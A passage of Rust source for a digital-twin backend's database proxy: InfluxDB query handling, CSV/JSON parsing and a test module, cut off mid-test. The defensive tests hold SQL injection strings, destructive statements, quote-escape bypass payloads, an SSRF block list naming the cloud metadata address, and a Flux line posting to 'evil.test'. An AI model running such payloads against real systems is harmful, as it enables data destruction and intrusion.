                    "from(bucket: \"{escaped_bucket}\") |> range(start: {range_start}) |> filter(fn: (r) => r._measurement == \"{escaped_m}\") |> limit(n: {limit})"
                );
                let (status, body) = send_influx_http(
                    &target,
                    Method::POST,
                    &query_path,
                    &[
                        ("authorization", &auth_val),
                        ("content-type", "application/vnd.flux"),
                        ("accept", "application/csv"),
                    ],
                    Bytes::from(flux),
                )
                .await?;
                if status >= 400 {
                    let msg = String::from_utf8_lossy(&body);
                    return Err(ApiError::BadGateway(format!(
                        "InfluxDB v2 查询失败 ({status}): {msg}"
                    )));
                }
                let csv_text = std::str::from_utf8(&body).map_err(|_| {
                    ApiError::BadGateway("InfluxDB v2 响应不是有效 UTF-8".to_owned())
                })?;
                let mut parsed = parse_influx_annotated_csv(csv_text, m);
                let mut tbl = if parsed.is_empty() {
                    ParsedTable {
                        sheets: Some(req.selected_tables.clone()),
                        active_sheet: Some(m.clone()),
                        table_name: Some(m.clone()),
                        columns: Vec::new(),
                        rows: Vec::new(),
                    }
                } else {
                    let mut t = parsed.swap_remove(0);
                    t.sheets = Some(req.selected_tables.clone());
                    t.active_sheet = Some(m.clone());
                    t.table_name = Some(m.clone());
                    t
                };
                if tbl.rows.len() > limit {
                    tbl.rows.truncate(limit);
                }
                tables.push(tbl);
            }
            return Ok((tables, Vec::new()));
        }

        let flux = prepare_flux_query(&req.sql, &req.params)?;
        let (status, body) = send_influx_http(
            &target,
            Method::POST,
            &query_path,
            &[
                ("authorization", &auth_val),
                ("content-type", "application/vnd.flux"),
                ("accept", "application/csv"),
            ],
            Bytes::from(flux),
        )
        .await?;
        if status >= 400 {
            let msg = String::from_utf8_lossy(&body);
            return Err(ApiError::InvalidDetail(format!(
                "InfluxDB v2 Flux 执行失败 ({status}): {msg}"
            )));
        }
        let csv_text = std::str::from_utf8(&body)
            .map_err(|_| ApiError::BadGateway("InfluxDB v2 响应不是有效 UTF-8".to_owned()))?;
        let mut tables = parse_influx_annotated_csv(csv_text, "flux_result");
        for tbl in &mut tables {
            if tbl.rows.len() > limit {
                tbl.rows.truncate(limit);
            }
        }
        return Ok((tables, Vec::new()));
    }

    // InfluxDB 3 (SQL)
    let db_name = req.conn.database.trim();
    if db_name.is_empty() {
        return Err(ApiError::Invalid("请先选择 InfluxDB 数据库"));
    }
    let auth_val = format!("Bearer {}", req.conn.token);

    if matches!(req.mode, DbQueryMode::Tables | DbQueryMode::Collection) {
        if req.selected_tables.is_empty() {
            return Err(ApiError::Invalid("请至少选择一个 InfluxDB 数据表"));
        }
        let mut tables = Vec::with_capacity(req.selected_tables.len());
        for tbl in &req.selected_tables {
            let safe_tbl = escape_double_quote_ident(tbl);
            let sql = format!("SELECT * FROM \"{safe_tbl}\" LIMIT {limit}");
            let body_bytes = serde_json::to_vec(&serde_json::json!({
                "db": db_name,
                "q": sql,
            }))?;
            let (status, resp_body) = send_influx_http(
                &target,
                Method::POST,
                "/api/v3/query_sql",
                &[
                    ("authorization", &auth_val),
                    ("content-type", "application/json"),
                    ("accept", "application/json"),
                ],
                Bytes::from(body_bytes),
            )
            .await?;
            if status >= 400 {
                let msg = String::from_utf8_lossy(&resp_body);
                return Err(ApiError::BadGateway(format!(
                    "InfluxDB v3 查询失败 ({status}): {msg}"
                )));
            }
            let mut parsed = parse_influx_v3_json_table(tbl, &resp_body)?;
            parsed.sheets = Some(req.selected_tables.clone());
            tables.push(parsed);
        }
        return Ok((tables, Vec::new()));
    }

    let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::InfluxSql)?;
    validate_readonly_sql(&prepared.sql, SqlDialect::InfluxSql)?;
    let mut params_json = Map::new();
    for (idx, val) in prepared.bindings.iter().enumerate() {
        let key = format!("p{}", idx + 1);
        let jval = match val {
            SqlBindValue::Int(i) => Value::Number(Number::from(*i)),
            SqlBindValue::Float(f) => Number::from_f64(*f).map_or(Value::Null, Value::Number),
            SqlBindValue::Bool(b) => Value::Bool(*b),
            SqlBindValue::Text(t) => Value::String(t.clone()),
        };
        params_json.insert(key, jval);
    }

    let body_bytes = serde_json::to_vec(&serde_json::json!({
        "db": db_name,
        "q": prepared.sql,
        "params": params_json,
    }))?;
    let (status, resp_body) = send_influx_http(
        &target,
        Method::POST,
        "/api/v3/query_sql",
        &[
            ("authorization", &auth_val),
            ("content-type", "application/json"),
            ("accept", "application/json"),
        ],
        Bytes::from(body_bytes),
    )
    .await?;
    if status >= 400 {
        let msg = String::from_utf8_lossy(&resp_body);
        return Err(ApiError::InvalidDetail(format!(
            "InfluxDB v3 SQL 执行失败 ({status}): {msg}"
        )));
    }
    let mut parsed = parse_influx_v3_json_table("sql_result", &resp_body)?;
    if parsed.rows.len() > limit {
        parsed.rows.truncate(limit);
    }
    Ok((vec![parsed], Vec::new()))
}

pub(crate) fn parse_influx_v3_json_table(
    table_name: &str,
    body: &[u8],
) -> Result<ParsedTable, ApiError> {
    let val: Value = serde_json::from_slice(body)
        .map_err(|err| ApiError::BadGateway(format!("InfluxDB v3 JSON 解析失败: {err}")))?;
    let items = match val {
        Value::Array(arr) => arr,
        Value::Object(mut obj) => obj
            .remove("rows")
            .and_then(|v| match v {
                Value::Array(arr) => Some(arr),
                _ => None,
            })
            .unwrap_or_default(),
        _ => Vec::new(),
    };

    let mut columns = Vec::new();
    let mut seen = HashSet::new();
    let mut rows = Vec::with_capacity(items.len());
    for item in items {
        if let Value::Object(map) = item {
            for k in map.keys() {
                if seen.insert(k.clone()) {
                    columns.push(k.clone());
                }
            }
            rows.push(Value::Object(map));
        }
    }

    Ok(ParsedTable {
        sheets: Some(vec![table_name.to_owned()]),
        active_sheet: Some(table_name.to_owned()),
        table_name: Some(table_name.to_owned()),
        columns,
        rows,
    })
}

pub(crate) fn parse_influx_annotated_csv(csv_text: &str, default_name: &str) -> Vec<ParsedTable> {
    let mut tables = Vec::new();
    let mut datatypes: Vec<String> = Vec::new();
    let mut header: Vec<String> = Vec::new();
    let mut rows: Vec<Value> = Vec::new();
    let mut table_idx = 0usize;

    for raw_line in csv_text.lines() {
        let line = raw_line.trim_end_matches('\r');
        if line.is_empty() {
            if !header.is_empty() {
                let name = if table_idx == 0 {
                    default_name.to_owned()
                } else {
                    format!("{default_name}_{}", table_idx + 1)
                };
                tables.push(ParsedTable {
                    sheets: None,
                    active_sheet: Some(name.clone()),
                    table_name: Some(name),
                    columns: std::mem::take(&mut header),
                    rows: std::mem::take(&mut rows),
                });
                table_idx += 1;
                datatypes.clear();
            }
            continue;
        }
        let fields = split_simple_csv_line(line);
        if line.starts_with("#datatype,") {
            datatypes = fields.into_iter().skip(1).collect();
            continue;
        }
        if line.starts_with("#group,") || line.starts_with("#default,") {
            continue;
        }
        if header.is_empty() {
            header = fields
                .into_iter()
                .enumerate()
                .filter_map(|(i, col)| {
                    if i == 0 && col.is_empty() {
                        None
                    } else {
                        Some(col)
                    }
                })
                .collect();
            continue;
        }
        // Data row: first column in annotated CSV is empty annotation slot
        let data_cells: Vec<String> = if fields.first().is_some_and(String::is_empty) {
            fields.into_iter().skip(1).collect()
        } else {
            fields
        };
        let mut map = Map::with_capacity(header.len());
        for (idx, col) in header.iter().enumerate() {
            let raw = data_cells.get(idx).map(String::as_str).unwrap_or("");
            let dtype = datatypes.get(idx).map(String::as_str).unwrap_or("string");
            let val = if raw.is_empty() {
                Value::Null
            } else {
                match dtype {
                    "long" | "unsignedLong" => raw.parse::<i64>().map_or_else(
                        |_| Value::String(raw.to_owned()),
                        |n| Value::Number(n.into()),
                    ),
                    "double" => raw
                        .parse::<f64>()
                        .ok()
                        .filter(|f| f.is_finite())
                        .and_then(Number::from_f64)
                        .map_or_else(|| Value::String(raw.to_owned()), Value::Number),
                    "boolean" => Value::Bool(raw.eq_ignore_ascii_case("true")),
                    _ => Value::String(raw.to_owned()),
                }
            };
            map.insert(col.clone(), val);
        }
        rows.push(Value::Object(map));
    }

    if !header.is_empty() {
        let name = if table_idx == 0 {
            default_name.to_owned()
        } else {
            format!("{default_name}_{}", table_idx + 1)
        };
        tables.push(ParsedTable {
            sheets: None,
            active_sheet: Some(name.clone()),
            table_name: Some(name),
            columns: header,
            rows,
        });
    }

    let names: Vec<String> = tables.iter().filter_map(|t| t.table_name.clone()).collect();
    for t in &mut tables {
        t.sheets = Some(names.clone());
    }
    tables
}

fn split_simple_csv_line(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    let mut chars = line.chars().peekable();
    while let Some(ch) = chars.next() {
        if in_quotes {
            if ch == '"' {
                if chars.peek() == Some(&'"') {
                    chars.next();
                    cur.push('"');
                } else {
                    in_quotes = false;
                }
            } else {
                cur.push(ch);
            }
        } else if ch == '"' {
            in_quotes = true;
        } else if ch == ',' {
            out.push(std::mem::take(&mut cur));
        } else {
            cur.push(ch);
        }
    }
    out.push(cur);
    out
}

#[cfg(test)]
mod tests {
    use std::{collections::HashMap, path::PathBuf, sync::Arc, time::Duration};

    use axum::{
        Json, Router,
        body::{Body, to_bytes},
        extract::Query,
        http::{HeaderMap, Method, Request, StatusCode, header},
        response::IntoResponse,
        routing::{get, post},
    };
    use digitaltwin_protocol::data_feed_generated as df_wire;
    use flatbuffers::FlatBufferBuilder;
    use mongodb::bson::{Bson, DateTime as BsonDateTime, doc, oid::ObjectId};
    use redis::aio::{ConnectionManager, ConnectionManagerConfig};
    use serde_json::{Value, json};
    use sqlx::{
        mysql::MySqlPoolOptions,
        sqlite::{SqliteConnectOptions, SqlitePoolOptions},
    };
    use tiberius::{ColumnData, EncryptionLevel};
    use tokio::net::TcpListener;
    use tower::ServiceExt;
    use uuid::Uuid;

    use super::{
        DataDbConfig, DbConnectParams, DbKind, DbQueryMode, DbQueryParams, SqlBindValue,
        SqlDialect, bson_to_json_value, build_mongo_options_with_host,
        build_postgres_options_with_host, build_tds_config, connect, decode_db_connect_request,
        decode_db_query_request, decode_tds_column_data, execute_db_connect, execute_db_query,
        is_mysql_wire_tx_optional, mongo_docs_to_table, mysql_wire_display_label,
        pg_client_encoding, pinned_driver_host, postgres_wire_display_label, prepare_flux_query,
        prepare_parameterized_sql, query, resolve_influx_url, validate_readonly_flux,
        validate_readonly_sql,
    };
    use crate::{
        AppState,
        data_proxy::{DataProxyConfig, decode_dtdf_table},
        error::ApiError,
        object_store::ObjectStore,
        scene,
    };

    fn make_mysql_conn(port: u16, password: &str, database: &str) -> DbConnectParams {
        DbConnectParams {
            kind: DbKind::Mysql,
            host: "127.0.0.1".to_owned(),
            port,
            username: "digitaltwin".to_owned(),
            password: password.to_owned(),
            database: database.to_owned(),
            schema: String::new(),
            charset: "utf8mb4".to_owned(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        }
    }

    #[tokio::test]
    async fn data_db_config_enforces_metadata_block_and_private_policy() {
        let default_cfg = DataDbConfig::default();
        assert!(
            default_cfg
                .validate_and_resolve("127.0.0.1", 3307)
                .await
                .is_ok()
        );
        assert!(
            default_cfg
                .validate_and_resolve("10.0.0.5", 5432)
                .await
                .is_ok()
        );
        assert!(
            default_cfg
                .validate_and_resolve("localhost", 3306)
                .await
                .is_ok()
        );

        for always_blocked in [
            "169.254.169.254",
            "0.0.0.0",
            "fe80::1",
            "::ffff:169.254.169.254",
            "64:ff9b::169.254.169.254",
            "64:ff9b:1::10.0.0.1",
            "2002:a9fe:a9fe::",
            "2001::1",
        ] {
            let err = default_cfg.validate_and_resolve(always_blocked, 3306).await;
            assert!(
                matches!(err, Err(ApiError::Forbidden(_))),
                "expected Forbidden for {always_blocked}, got {err:?}"
            );
        }

        let nat64_allowed = DataDbConfig::parse("64:ff9b::169.254.169.254,2002:a9fe:a9fe::", true);
        assert!(
            nat64_allowed
                .validate_and_resolve("64:ff9b::169.254.169.254", 3306)
                .await
                .is_ok()
        );
        assert!(
            nat64_allowed
                .validate_and_resolve("2002:a9fe:a9fe::", 3306)
                .await
                .is_ok()
        );

        let strict_cfg = DataDbConfig::parse("127.0.0.1:3307", false);
        assert!(
            strict_cfg
                .validate_and_resolve("127.0.0.1", 3307)
                .await
                .is_ok()
        );
        assert!(matches!(
            strict_cfg.validate_and_resolve("127.0.0.1", 5432).await,
            Err(ApiError::Forbidden(_))
        ));
        assert!(matches!(
            strict_cfg.validate_and_resolve("10.0.0.1", 5432).await,
            Err(ApiError::Forbidden(_))
        ));
        assert!(matches!(
            strict_cfg.validate_and_resolve("localhost", 3306).await,
            Err(ApiError::Forbidden(_))
        ));
    }

    #[test]
    fn prepares_parameterized_sql_and_enforces_readonly_guard() {
        let mut params = HashMap::new();
        params.insert("min_temp".to_owned(), "25".to_owned());
        params.insert("kw".to_owned(), "east' OR '1'='1".to_owned());
        params.insert("region".to_owned(), "华东".to_owned());

        let mysql_prep = prepare_parameterized_sql(
            "SELECT * FROM sensors WHERE temp >= {min_temp:10} AND name LIKE '%{kw:default}%' AND region = {:region} -- {ignored:1}",
            &params,
            SqlDialect::Mysql,
        )
        .expect("mysql prep");
        assert_eq!(
            mysql_prep.sql,
            "SELECT * FROM sensors WHERE temp >= ? AND name LIKE ? AND region = ? -- {ignored:1}"
        );
        assert_eq!(
            mysql_prep.bindings,
            vec![
                SqlBindValue::Int(25),
                SqlBindValue::Text("%east' OR '1'='1%".to_owned()),
                SqlBindValue::Text("华东".to_owned()),
            ]
        );
        assert!(validate_readonly_sql(&mysql_prep.sql, SqlDialect::Mysql).is_ok());

        let pg_prep = prepare_parameterized_sql(
            "SELECT * FROM sensors WHERE temp >= {min_temp:10} AND active = {active:true}",
            &params,
            SqlDialect::Postgres,
        )
        .expect("pg prep");
        assert_eq!(
            pg_prep.sql,
            "SELECT * FROM sensors WHERE temp >= $1 AND active = $2"
        );
        assert_eq!(
            pg_prep.bindings,
            vec![SqlBindValue::Int(25), SqlBindValue::Bool(true)]
        );

        let mssql_prep = prepare_parameterized_sql(
            "SELECT TOP 10 * FROM [sensors] WHERE score >= {score:9.5}",
            &params,
            SqlDialect::Mssql,
        )
        .expect("mssql prep");
        assert_eq!(
            mssql_prep.sql,
            "SELECT TOP 10 * FROM [sensors] WHERE score >= @P1"
        );
        assert_eq!(mssql_prep.bindings, vec![SqlBindValue::Float(9.5)]);

        assert!(
            validate_readonly_sql("SELECT REPLACE(name, 'a', 'b') FROM t;", SqlDialect::Mysql)
                .is_ok()
        );
        assert!(
            validate_readonly_sql(
                "WITH cte AS (SELECT 1) SELECT * FROM cte",
                SqlDialect::Postgres
            )
            .is_ok()
        );
        assert!(validate_readonly_sql("SHOW TABLES", SqlDialect::Mysql).is_ok());

        for dangerous in [
            "DROP TABLE users",
            "DELETE FROM users WHERE id = 1",
            "UPDATE users SET admin = 1",
            "INSERT INTO users VALUES (1)",
            "ALTER TABLE users ADD col INT",
            "TRUNCATE TABLE users",
            "SELECT * FROM users; DROP TABLE users",
            "SELECT * INTO backup_users FROM users",
            "EXEC sp_help",
            "PRAGMA table_info(users)",
        ] {
            for dialect in [
                SqlDialect::Mysql,
                SqlDialect::Sqlite,
                SqlDialect::Postgres,
                SqlDialect::Mssql,
                SqlDialect::InfluxSql,
            ] {
                assert!(
                    validate_readonly_sql(dangerous, dialect).is_err(),
                    "expected rejection for `{dangerous}` on {dialect:?}"
                );
            }
        }

        let flux = prepare_flux_query(
            r#"from(bucket: "{bucket:default}") |> range(start: {range:-1h}) |> filter(fn: (r) => r._measurement == "{:m}")"#,
            &HashMap::from([("bucket".to_owned(), "iot".to_owned()), ("m".to_owned(), "cpu".to_owned())]),
        )
        .expect("flux prep");
        assert!(flux.contains(r#"from(bucket: "iot")"#));
        assert!(flux.contains("range(start: -1h)"));
        assert!(validate_readonly_flux(r#"from(bucket: "iot") |> to(bucket: "evil")"#).is_err());
        assert!(validate_readonly_flux(r#"experimental.to(bucket: "evil")"#).is_err());
        assert!(validate_readonly_flux(r#"http.post(url: "https://evil.test")"#).is_err());
    }

    #[tokio::test]
    async fn real_sqlite_bytes_connect_query_cleanup_and_validation() {
        let builder_path =
            std::env::temp_dir().join(format!("dt_sqlite_fixture_{}.db", Uuid::new_v4()));
        {
            let opts = SqliteConnectOptions::new()
                .filename(&builder_path)
                .create_if_missing(true);
            let pool = SqlitePoolOptions::new()
                .max_connections(1)
                .connect_with(opts)
                .await
                .expect("create fixture sqlite");
            sqlx::query("CREATE TABLE devices (id INTEGER PRIMARY KEY, name TEXT, temp REAL, online INTEGER)")
                .execute(&pool)
                .await
                .expect("create devices");
            sqlx::query("INSERT INTO devices (id, name, temp, online) VALUES (1, 'Pump-A', 36.5, 1), (2, 'Valve-B', 18.0, 0)")
                .execute(&pool)
                .await
                .expect("insert devices");
            sqlx::query("CREATE TABLE metrics (k TEXT, v INTEGER)")
                .execute(&pool)
                .await
                .expect("create metrics");
            sqlx::query("INSERT INTO metrics (k, v) VALUES ('uptime', 99), ('alerts', 3)")
                .execute(&pool)
                .await
                .expect("insert metrics");
            pool.close().await;
        }
        let sqlite_bytes = tokio::fs::read(&builder_path).await.expect("read db bytes");
        let _ = tokio::fs::remove_file(&builder_path).await;

        let cfg = DataDbConfig::default();
        let conn = DbConnectParams {
            kind: DbKind::Sqlite,
            host: String::new(),
            port: 0,
            username: String::new(),
            password: String::new(),
            database: String::new(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: sqlite_bytes.clone(),
        };

        let connect_res = execute_db_connect(&cfg, conn.clone())
            .await
            .expect("sqlite connect");
        assert!(connect_res.ok);
        assert_eq!(connect_res.databases, vec!["main"]);
        assert_eq!(connect_res.tables.len(), 2);

        // Empty selected_tables extracts all user tables
        let (all_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: conn.clone(),
                mode: DbQueryMode::Tables,
                selected_tables: Vec::new(),
                sql: String::new(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("sqlite extract all");
        assert_eq!(all_tables.len(), 2);
        assert_eq!(all_tables[0].table_name.as_deref(), Some("devices"));
        assert_eq!(all_tables[0].rows.len(), 2);
        assert_eq!(all_tables[1].table_name.as_deref(), Some("metrics"));
        assert_eq!(all_tables[1].rows.len(), 2);

        // Parameterized SQL query on SQLite
        let (sql_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT name, temp FROM devices WHERE temp >= {min_t:25}".to_owned(),
                params: HashMap::from([("min_t".to_owned(), "20".to_owned())]),
                max_rows: 100,
            },
        )
        .await
        .expect("sqlite sql");
        assert_eq!(sql_tables[0].rows.len(), 1);
        assert_eq!(sql_tables[0].rows[0]["name"], "Pump-A");

        // Adversarial non-MySQL quote-escape bypasses rejected before touching SQLite
        for bypass_sql in [
            r"SELECT '\' ; PRAGMA table_info(sqlite_master); -- '",
            r"SELECT 'a\'; DROP TABLE devices -- '",
            r"WITH x AS (SELECT '\'), y AS (DELETE FROM devices) SELECT 1 -- '",
        ] {
            let bypass_err = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: conn.clone(),
                    mode: DbQueryMode::Sql,
                    selected_tables: Vec::new(),
                    sql: bypass_sql.to_owned(),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await;
            assert!(
                matches!(
                    bypass_err,
                    Err(ApiError::Invalid(_)) | Err(ApiError::InvalidDetail(_))
                ),
                "expected rejection for sqlite `{bypass_sql}`, got {bypass_err:?}"
            );
        }

        // Invalid magic & oversized rejection
        let mut bad_conn = conn.clone();
        bad_conn.sqlite_bytes = b"not a sqlite file".to_vec();
        assert!(matches!(
            execute_db_connect(&cfg, bad_conn).await,
            Err(ApiError::Invalid(_))
        ));

        let mut huge_conn = conn;
        huge_conn.sqlite_bytes = vec![0u8; super::MAX_SQLITE_BYTES + 1];
        assert!(matches!(
            execute_db_connect(&cfg, huge_conn).await,
            Err(ApiError::Invalid(_))
        ));

        // Ensure no digitaltwin_sqlite_*.db temp files leaked
        let mut dir = tokio::fs::read_dir(std::env::temp_dir())
            .await
            .expect("read temp dir");
        while let Some(entry) = dir.next_entry().await.expect("next entry") {
            let name = entry.file_name().to_string_lossy().into_owned();
            assert!(
                !name.starts_with("digitaltwin_sqlite_"),
                "leaked sqlite temp file: {name}"
            );
        }
    }

    #[tokio::test]
    async fn real_mysql_connect_query_params_injection_and_ddl_guard() {
        let cfg = DataDbConfig::default();

        // 1. Empty password rejected with "请输入密码"
        let empty_pwd = make_mysql_conn(3307, "", "digitaltwin");
        assert!(matches!(
            execute_db_connect(&cfg, empty_pwd).await,
            Err(ApiError::Invalid("请输入密码"))
        ));

        // 2. Wrong password returns ok = false
        let bad_pwd = make_mysql_conn(3307, "wrong-password-xyz", "digitaltwin");
        let bad_res = execute_db_connect(&cfg, bad_pwd)
            .await
            .expect("ok=false resp");
        assert!(!bad_res.ok);

        // 3. Create ephemeral table in real MySQL 127.0.0.1:3307
        let db_url = std::env::var("DATABASE_URL").unwrap_or_else(|_| {
            "mysql://digitaltwin:digitaltwin-local@127.0.0.1:3307/digitaltwin?ssl-mode=DISABLED"
                .to_owned()
        });
        let pool = MySqlPoolOptions::new()
            .max_connections(2)
            .acquire_timeout(Duration::from_secs(5))
            .connect(&db_url)
            .await
            .expect("connect to real MySQL 127.0.0.1:3307");

        let tbl_name = format!(
            "m1_test_sensors_{}",
            Uuid::new_v4().simple().to_string()[..8].to_owned()
        );
        sqlx::query(&format!(
            "CREATE TABLE `{tbl_name}` (id INT PRIMARY KEY, zone VARCHAR(64), temp DOUBLE, active TINYINT(1))"
        ))
        .execute(&pool)
        .await
        .expect("create test table");
        sqlx::query(&format!(
            "INSERT INTO `{tbl_name}` (id, zone, temp, active) VALUES (1, 'east-zone', 31.5, 1), (2, 'west-zone', 12.0, 0)"
        ))
        .execute(&pool)
        .await
        .expect("insert test rows");

        // 4. Test Axum DTDF /api/data-db/connect and /api/data-db/query
        let redis_url =
            std::env::var("REDIS_URL").unwrap_or_else(|_| "redis://127.0.0.1:6380/".to_owned());
        let redis_client = redis::Client::open(redis_url).expect("redis");
        let redis = ConnectionManager::new_with_config(
            redis_client,
            ConnectionManagerConfig::new()
                .set_connection_timeout(Duration::from_secs(2))
                .set_response_timeout(Duration::from_millis(400)),
        )
        .await
        .expect("redis conn");
        let storage =
            ObjectStore::from_env(std::env::temp_dir().join("dt_db_test_store")).expect("s3");
        let multipart =
            crate::project_files::MultipartUploadStore::new(storage.local_fallback_root());
        let state = AppState {
            mysql: pool.clone(),
            redis,
            storage,
            multipart,
            auth: crate::auth::AuthConfig::for_test(),
            templates: Arc::from(Vec::new()),
            data_proxy: DataProxyConfig::default(),
            data_db: DataDbConfig::default(),
            publish_dir: PathBuf::from("."),
            realtime: crate::realtime::RealtimeHub::for_test(),
        };
        let app = Router::new()
            .route("/api/data-db/connect", post(connect))
            .route("/api/data-db/query", post(query))
            .with_state(state);

        // Build DTDF DbConnectRequest
        let mut fbb = FlatBufferBuilder::new();
        let host = fbb.create_string("127.0.0.1");
        let user = fbb.create_string("digitaltwin");
        let pass = fbb.create_string("digitaltwin-local");
        let db = fbb.create_string("digitaltwin");
        let charset = fbb.create_string("utf8mb4");
        let conn_req = df_wire::DbConnectRequest::create(
            &mut fbb,
            &df_wire::DbConnectRequestArgs {
                kind: df_wire::DbKind::Mysql,
                host: Some(host),
                port: 3307,
                username: Some(user),
                password: Some(pass),
                database: Some(db),
                charset: Some(charset),
                ..Default::default()
            },
        );
        let env = df_wire::DataFeedEnvelope::create(
            &mut fbb,
            &df_wire::DataFeedEnvelopeArgs {
                kind: df_wire::DataFeedKind::DbConnectRequest,
                db_connect_request: Some(conn_req),
                ..Default::default()
            },
        );
        df_wire::finish_data_feed_envelope_buffer(&mut fbb, env);

        let conn_http_resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method(Method::POST)
                    .uri("/api/data-db/connect")
                    .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                    .body(Body::from(fbb.finished_data().to_vec()))
                    .expect("req"),
            )
            .await
            .expect("resp");
        assert_eq!(conn_http_resp.status(), StatusCode::OK);
        let conn_bytes = to_bytes(conn_http_resp.into_body(), 1024 * 1024)
            .await
            .expect("bytes");
        let conn_env = df_wire::root_as_data_feed_envelope_with_opts(
            &scene::dtdf_verifier_options(),
            &conn_bytes,
        )
        .expect("dtdf");
        let dc = conn_env.db_connect_response().expect("dc");
        assert!(dc.ok());
        assert!(
            dc.databases()
                .expect("dbs")
                .iter()
                .any(|d| d == "digitaltwin")
        );
        assert!(
            dc.tables()
                .expect("tbls")
                .iter()
                .any(|t| t.name() == tbl_name)
        );

        // Build DTDF DbQueryRequest (Tables mode)
        let mut fbb_q = FlatBufferBuilder::new();
        let host_q = fbb_q.create_string("127.0.0.1");
        let user_q = fbb_q.create_string("digitaltwin");
        let pass_q = fbb_q.create_string("digitaltwin-local");
        let db_q = fbb_q.create_string("digitaltwin");
        let sel_off = fbb_q.create_string(&tbl_name);
        let sel_vec = fbb_q.create_vector(&[sel_off]);
        let q_req = df_wire::DbQueryRequest::create(
            &mut fbb_q,
            &df_wire::DbQueryRequestArgs {
                kind: df_wire::DbKind::Mysql,
                host: Some(host_q),
                port: 3307,
                username: Some(user_q),
                password: Some(pass_q),
                database: Some(db_q),
                mode: df_wire::DbQueryMode::Tables,
                selected_tables: Some(sel_vec),
                max_rows: 50,
                ..Default::default()
            },
        );
        let env_q = df_wire::DataFeedEnvelope::create(
            &mut fbb_q,
            &df_wire::DataFeedEnvelopeArgs {
                kind: df_wire::DataFeedKind::DbQueryRequest,
                db_query_request: Some(q_req),
                ..Default::default()
            },
        );
        df_wire::finish_data_feed_envelope_buffer(&mut fbb_q, env_q);

        let q_http_resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method(Method::POST)
                    .uri("/api/data-db/query")
                    .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                    .body(Body::from(fbb_q.finished_data().to_vec()))
                    .expect("req"),
            )
            .await
            .expect("resp");
        assert_eq!(q_http_resp.status(), StatusCode::OK);
        let q_bytes = to_bytes(q_http_resp.into_body(), 1024 * 1024)
            .await
            .expect("bytes");
        let q_env = df_wire::root_as_data_feed_envelope_with_opts(
            &scene::dtdf_verifier_options(),
            &q_bytes,
        )
        .expect("dtdf");
        let qr = q_env.db_query_response().expect("qr");
        let parsed_tbl = decode_dtdf_table(qr.tables().expect("tbls").get(0)).expect("decode tbl");
        assert_eq!(parsed_tbl.rows.len(), 2);
        assert_eq!(parsed_tbl.rows[0]["zone"], "east-zone");

        // Parameterized SQL + SQL injection attempt safely bound
        let mysql_conn = make_mysql_conn(3307, "digitaltwin-local", "digitaltwin");
        let (sql_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: format!(
                    "SELECT id, zone, temp FROM `{tbl_name}` WHERE temp >= {{min_temp:10}} AND zone LIKE '%{{kw:east}}%'"
                ),
                params: HashMap::from([("min_temp".to_owned(), "20".to_owned())]),
                max_rows: 100,
            },
        )
        .await
        .expect("mysql sql");
        assert_eq!(sql_tables[0].rows.len(), 1);
        assert_eq!(sql_tables[0].rows[0]["id"], 1);

        let (inj_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: format!("SELECT id FROM `{tbl_name}` WHERE zone = {{:z}}"),
                params: HashMap::from([("z".to_owned(), "x' OR '1'='1".to_owned())]),
                max_rows: 100,
            },
        )
        .await
        .expect("sql injection safely bound");
        assert_eq!(inj_tables[0].rows.len(), 0);

        // DDL/DML, MySQL conditional comments, # comments & \" escapes rejected; legitimate escaped quotes & # comments work
        let (escaped_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: r"SELECT 'a\'b' AS v".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("mysql escaped quote");
        assert_eq!(escaped_tables[0].rows[0]["v"], "a'b");

        let (dq_escaped_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: r#"SELECT "a\"b" AS v"#.to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("mysql double-quoted escaped quote");
        assert_eq!(dq_escaped_tables[0].rows[0]["v"], r#"a"b"#);

        let (hash_comment_tables, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT 1 AS v # valid comment\n".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("mysql valid # comment");
        assert_eq!(hash_comment_tables[0].rows[0]["v"], 1);

        for valid_dash_sql in [
            "SELECT 1 AS v -- ok\n",
            "SELECT 1 AS v --\tok\n",
            "SELECT 1 AS v --\n",
            "SELECT 1 AS v --",
        ] {
            let (dash_tbls, _, _) = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: mysql_conn.clone(),
                    mode: DbQueryMode::Sql,
                    selected_tables: Vec::new(),
                    sql: valid_dash_sql.to_owned(),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await
            .unwrap_or_else(|e| {
